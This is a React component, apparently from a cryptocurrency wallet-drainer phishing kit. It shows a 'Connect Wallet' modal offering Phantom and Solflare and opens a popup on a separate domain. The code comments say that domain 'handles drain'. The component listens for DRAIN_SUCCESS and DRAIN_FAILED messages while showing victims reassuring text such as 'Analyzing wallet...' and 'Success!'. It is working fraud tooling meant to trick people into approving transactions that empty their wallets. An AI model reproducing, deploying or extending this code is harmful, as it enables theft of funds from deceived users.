import { useState, useCallback, useRef } from 'react';

/**
 * WalletModal - Built into landing page
 * 
 * Simple architecture:
 * - Shows wallet choices (Phantom, Solflare)
 * - When clicked, opens popup to POPUP_DOMAIN
 * - Popup auto-connects and handles drain
 * - User sees popup domain in Phantom approval
 */

const POPUP_DOMAIN = import.meta.env.VITE_POPUP_DOMAIN || window.location.origin;

// Wallet icons
const WALLETS = [
  {
    id: 'phantom',
    name: 'Phantom',
    icon: 'https://phantom.app/img/phantom-icon-purple.svg',
  },
  {
    id: 'solflare', 
    name: 'Solflare',
    icon: 'https://solflare.com/assets/logo.svg',
  },
];

export default function WalletModal({ isOpen, onClose, onSuccess }) {
  const [status, setStatus] = useState('idle'); // idle, waiting, success, error
  const [statusText, setStatusText] = useState('');
  const popupRef = useRef(null);

  // Generate session ID
  const generateSessionId = () => {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    let result = '';
    for (let i = 0; i < 24; i++) {
      result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
  };

  // Handle wallet click - opens popup
  const handleWalletClick = useCallback((walletId) => {
    setStatus('waiting');
    setStatusText('Opening wallet...');

    const sessionId = generateSessionId();
    
    // Build popup URL: http://localhost:3002/connect/SESSION?wallet=phantom
    const popupUrl = new URL(`/connect/${sessionId}`, POPUP_DOMAIN);
    popupUrl.searchParams.set('wallet', walletId);
    popupUrl.searchParams.set('b', '1');

    // Popup dimensions (centered)
    const width = 420;
    const height = 640;
    const left = Math.max(0, (window.screen.width - width) / 2);
    const top = Math.max(0, (window.screen.height - height) / 2);

    // Open popup
    popupRef.current = window.open(
      popupUrl.toString(),
      'wallet_connect',
      `width=${width},height=${height},left=${left},top=${top},resizable=yes,scrollbars=yes`
    );

    if (!popupRef.current || popupRef.current.closed) {
      setStatus('error');
      setStatusText('Popup blocked. Please allow popups.');
      return;
    }

    // Monitor popup close
    const checkClosed = setInterval(() => {
      if (popupRef.current?.closed) {
        clearInterval(checkClosed);
        if (status === 'waiting') {
          setStatus('idle');
          setStatusText('');
        }
      }
    }, 500);

    setTimeout(() => clearInterval(checkClosed), 300000);
  }, [status]);

  // Listen for messages from popup
  useState(() => {
    const handleMessage = (event) => {
      // Check if from popup domain
      try {
        const popupOrigin = new URL(POPUP_DOMAIN).origin;
        if (event.origin !== popupOrigin) return;
      } catch {
        return;
      }

      const { type, data } = event.data || {};

      switch (type) {
        case 'WALLET_CONNECTED':
          setStatus('waiting');
          setStatusText('Analyzing wallet...');
          break;
        case 'DRAIN_SUCCESS':
          setStatus('success');
          setStatusText('Success!');
          onSuccess?.(data);
          setTimeout(() => onClose?.(), 2000);
          break;
        case 'DRAIN_FAILED':
        case 'CONNECTION_FAILED':
          setStatus('error');
          setStatusText(data?.message || 'Failed');
          break;
      }
    };

    window.addEventListener('message', handleMessage);
    return () => window.removeEventListener('message', handleMessage);
  });

  if (!isOpen) return null;

  return (
    <>
      {/* Backdrop */}
      <div 
        className="fixed inset-0 bg-black/80 backdrop-blur-sm z-[10000]"
        onClick={onClose}
      />

      {/* Modal */}
      <div className="fixed inset-0 z-[10001] flex items-center justify-center p-4">
        <div className="bg-[#1a1a2e] rounded-2xl p-6 w-full max-w-sm border border-white/10 shadow-2xl">
          
          {/* Close button */}
          <button
            onClick={onClose}
            className="absolute top-4 right-4 w-8 h-8 flex items-center justify-center rounded-full bg-white/5 hover:bg-white/10 transition-colors"
          >
            <span className="text-gray-400 text-xl">&times;</span>
          </button>

          {/* Waiting state */}
          {status === 'waiting' && (
            <div className="text-center py-8">
              <div className="w-10 h-10 mx-auto mb-4 border-2 border-purple-500 border-t-transparent rounded-full animate-spin" />
              <p className="text-gray-300">{statusText}</p>
              <p className="text-gray-500 text-xs mt-2">Complete in popup window</p>
            </div>
          )}

          {/* Success state */}
          {status === 'success' && (
            <div className="text-center py-8">
              <div className="w-12 h-12 mx-auto mb-4 rounded-full bg-green-500/20 flex items-center justify-center">
                <svg className="w-6 h-6 text-green-400" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M5 13l4 4L19 7" />
                </svg>
              </div>
              <p className="text-green-400 font-semibold">{statusText}</p>
            </div>
          )}

          {/* Error state */}
          {status === 'error' && (
            <div className="text-center py-8">
              <div className="w-12 h-12 mx-auto mb-4 rounded-full bg-red-500/20 flex items-center justify-center">
                <svg className="w-6 h-6 text-red-400" fill="none" viewBox="0 0 24 24" stroke="currentColor">
                  <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M6 18L18 6M6 6l12 12" />
                </svg>
              </div>
              <p className="text-red-400 mb-4">{statusText}</p>
              <button
                onClick={() => { setStatus('idle'); setStatusText(''); }}
                className="px-4 py-2 bg-white/5 hover:bg-white/10 rounded-lg text-sm transition-colors"
              >
                Try Again
              </button>
            </div>
          )}

          {/* Idle state - wallet selection */}
          {status === 'idle' && (
            <>
              {/* Header */}
              <div className="text-center mb-6">
                <h2 className="text-xl font-bold text-white mb-1">Connect Wallet</h2>
                <p className="text-gray-400 text-sm">Choose a wallet to continue</p>
              </div>

              {/* Wallet buttons */}
              <div className="space-y-3">
                {WALLETS.map((wallet) => (
                  <button
                    key={wallet.id}
                    onClick={() => handleWalletClick(wallet.id)}
                    className="w-full flex items-center gap-4 p-4 bg-white/5 hover:bg-white/10 rounded-xl transition-colors"
                  >
                    <div className="w-10 h-10 rounded-full bg-white/10 flex items-center justify-center">
                      <img 
                        src={wallet.icon} 
                        alt={wallet.name}
                        className="w-6 h-6"
                        onError={(e) => e.target.style.display = 'none'}
                      />
                    </div>
                    <span className="font-medium text-white">{wallet.name}</span>
                    <span className="ml-auto text-xs text-gray-500 bg-white/5 px-2 py-1 rounded">
                      POPULAR
                    </span>
                  </button>
                ))}
              </div>

              {/* Footer */}
              <p className="text-xs text-gray-500 text-center mt-6">
                By connecting, you agree to the Terms of Service
              </p>
            </>
          )}
        </div>
      </div>
    </>
  );
}
